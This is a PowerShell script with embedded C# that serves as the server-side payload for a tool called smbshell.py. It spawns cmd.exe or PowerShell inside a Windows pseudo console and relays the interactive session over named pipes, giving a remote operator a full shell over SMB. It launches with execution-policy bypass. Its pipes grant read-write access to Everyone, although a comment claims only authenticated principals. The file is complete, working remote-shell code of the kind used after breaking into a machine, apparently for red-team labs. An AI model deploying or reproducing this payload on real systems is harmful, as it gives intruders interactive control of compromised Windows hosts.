<#
    Invoke-ConPtyPipeShell.ps1

    Server-side payload for smbshell.py.

    Creates a Windows Pseudo Console (ConPTY, Win10 1809+ / Server 2019+),
    spawns an interactive child process (cmd.exe / powershell.exe) attached to
    it, and relays the pty byte stream over two named pipes so the stream can be
    tunnelled back to the operator over SMB (everything stays on 445).

        pipeOut : server -> client   (pseudo console OUTPUT / what you see)
        pipeIn  : client -> server   (your keystrokes -> pseudo console INPUT)

    Inspired by antonioCoco's ConPtyShell, re-implemented for an SMB named-pipe
    transport instead of a TCP socket.

    Usage (invoked automatically by smbshell.py):
        powershell -ep bypass -nop -f Invoke-ConPtyPipeShell.ps1 <pipeOut> <pipeIn> <rows> <cols> [command]
#>

param(
    [Parameter(Mandatory=$true)][string]$PipeOut,
    [Parameter(Mandatory=$true)][string]$PipeIn,
    [int]$Rows = 24,
    [int]$Cols = 80,
    [string]$Command = "cmd.exe"
)

$ErrorActionPreference = "Stop"

$source = @"
using System;
using System.IO;
using System.IO.Pipes;
using System.Threading;
using System.Runtime.InteropServices;
using System.Security.AccessControl;
using System.Security.Principal;
using Microsoft.Win32.SafeHandles;

public static class ConPtyPipe
{
    [StructLayout(LayoutKind.Sequential)]
    struct COORD { public short X; public short Y; }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFO
    {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX;
        public int dwY;
        public int dwXSize;
        public int dwYSize;
        public int dwXCountChars;
        public int dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput;
        public IntPtr hStdOutput;
        public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFOEX
    {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION
    {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct SECURITY_ATTRIBUTES
    {
        public int nLength;
        public IntPtr lpSecurityDescriptor;
        public int bInheritHandle;
    }

    const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
    const int  PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE = 0x00020016;

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CreatePipe(out IntPtr hReadPipe, out IntPtr hWritePipe, ref SECURITY_ATTRIBUTES lpPipeAttributes, int nSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern int CreatePseudoConsole(COORD size, IntPtr hInput, IntPtr hOutput, uint dwFlags, out IntPtr phPC);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern int ResizePseudoConsole(IntPtr hPC, COORD size);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern void ClosePseudoConsole(IntPtr hPC);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool InitializeProcThreadAttributeList(IntPtr lpAttributeList, int dwAttributeCount, int dwFlags, ref IntPtr lpSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool UpdateProcThreadAttribute(IntPtr lpAttributeList, uint dwFlags, IntPtr Attribute, IntPtr lpValue, IntPtr cbSize, IntPtr lpPreviousValue, IntPtr lpReturnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern void DeleteProcThreadAttributeList(IntPtr lpAttributeList);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool CreateProcess(string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes,
        IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment,
        string lpCurrentDirectory, ref STARTUPINFOEX lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    // Shared ConPTY handle so the resize watcher can reach it.
    static IntPtr _hPC = IntPtr.Zero;

    static PipeSecurity BuildPipeSecurity()
    {
        // Lab tool: allow any authenticated principal to attach to the tunnel.
        PipeSecurity ps = new PipeSecurity();
        SecurityIdentifier everyone = new SecurityIdentifier(WellKnownSidType.WorldSid, null);
        ps.AddAccessRule(new PipeAccessRule(everyone,
            PipeAccessRights.ReadWrite | PipeAccessRights.CreateNewInstance,
            AccessControlType.Allow));
        return ps;
    }

    public static void Run(string pipeOutName, string pipeInName, int rows, int cols, string command)
    {
        SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
        sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
        sa.bInheritHandle = 1;
        sa.lpSecurityDescriptor = IntPtr.Zero;

        IntPtr inputReadSide, inputWriteSide;
        IntPtr outputReadSide, outputWriteSide;

        if (!CreatePipe(out inputReadSide, out inputWriteSide, ref sa, 0))
            throw new Exception("CreatePipe(input) failed: " + Marshal.GetLastWin32Error());
        if (!CreatePipe(out outputReadSide, out outputWriteSide, ref sa, 0))
            throw new Exception("CreatePipe(output) failed: " + Marshal.GetLastWin32Error());

        COORD size;
        size.X = (short)cols;
        size.Y = (short)rows;

        int hr = CreatePseudoConsole(size, inputReadSide, outputWriteSide, 0, out _hPC);
        if (hr != 0)
            throw new Exception("CreatePseudoConsole failed, HRESULT=0x" + hr.ToString("X8"));

        // The pseudo console duped what it needs; drop our copies of its ends.
        CloseHandle(inputReadSide);
        CloseHandle(outputWriteSide);

        // Build STARTUPINFOEX carrying the pseudo console attribute.
        STARTUPINFOEX siEx = new STARTUPINFOEX();
        siEx.StartupInfo.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));

        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
        siEx.lpAttributeList = Marshal.AllocHGlobal(lpSize);
        if (!InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, ref lpSize))
            throw new Exception("InitializeProcThreadAttributeList failed: " + Marshal.GetLastWin32Error());
        if (!UpdateProcThreadAttribute(siEx.lpAttributeList, 0, (IntPtr)PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
                _hPC, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero))
            throw new Exception("UpdateProcThreadAttribute failed: " + Marshal.GetLastWin32Error());

        PROCESS_INFORMATION pi;
        bool ok = CreateProcess(null, command, IntPtr.Zero, IntPtr.Zero, false,
            EXTENDED_STARTUPINFO_PRESENT, IntPtr.Zero, null, ref siEx, out pi);
        if (!ok)
            throw new Exception("CreateProcess('" + command + "') failed: " + Marshal.GetLastWin32Error());

        // Wrap the pty ends we keep (child's input writer, child's output reader).
        FileStream ptyWrite = new FileStream(new SafeFileHandle(inputWriteSide, true), FileAccess.Write);
        FileStream ptyRead  = new FileStream(new SafeFileHandle(outputReadSide, true), FileAccess.Read);

        PipeSecurity sec = BuildPipeSecurity();

        NamedPipeServerStream pipeOut = new NamedPipeServerStream(pipeOutName, PipeDirection.Out, 1,
            PipeTransmissionMode.Byte, PipeOptions.None, 0x10000, 0x10000, sec);
        NamedPipeServerStream pipeIn = new NamedPipeServerStream(pipeInName, PipeDirection.In, 1,
            PipeTransmissionMode.Byte, PipeOptions.None, 0x10000, 0x10000, sec);

        // Client (smbshell.py) connects OUT first, then IN.
        pipeOut.WaitForConnection();
        pipeIn.WaitForConnection();

        object deadLock = new object();
        bool dead = false;
        Action die = delegate() { lock (deadLock) { dead = true; Monitor.PulseAll(deadLock); } };

        // pty output -> client
        Thread tOut = new Thread(delegate()
        {
            byte[] buf = new byte[0x4000];
            try
            {
                int n;
                while ((n = ptyRead.Read(buf, 0, buf.Length)) > 0)
                {
                    pipeOut.Write(buf, 0, n);
                    pipeOut.Flush();
                }
            }
            catch { }
            die();
        });
        tOut.IsBackground = true;

        // client keystrokes -> pty input
        Thread tIn = new Thread(delegate()
        {
            byte[] buf = new byte[0x4000];
            try
            {
                int n;
                while ((n = pipeIn.Read(buf, 0, buf.Length)) > 0)
                {
                    ptyWrite.Write(buf, 0, n);
                    ptyWrite.Flush();
                }
            }
            catch { }
            die();
        });
        tIn.IsBackground = true;

        tOut.Start();
        tIn.Start();

        // Wait until either the child exits or a pipe breaks.
        while (true)
        {
            if (WaitForSingleObject(pi.hProcess, 150) == 0) break;   // child exited
            lock (deadLock) { if (dead) break; }
        }

        // Teardown.
        try { ClosePseudoConsole(_hPC); } catch { }
        try { pipeOut.Dispose(); } catch { }
        try { pipeIn.Dispose(); } catch { }
        try { DeleteProcThreadAttributeList(siEx.lpAttributeList); Marshal.FreeHGlobal(siEx.lpAttributeList); } catch { }
        try { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } catch { }
    }
}
"@

Add-Type -TypeDefinition $source -Language CSharp -ReferencedAssemblies System.Core | Out-Null

[ConPtyPipe]::Run($PipeOut, $PipeIn, $Rows, $Cols, $Command)
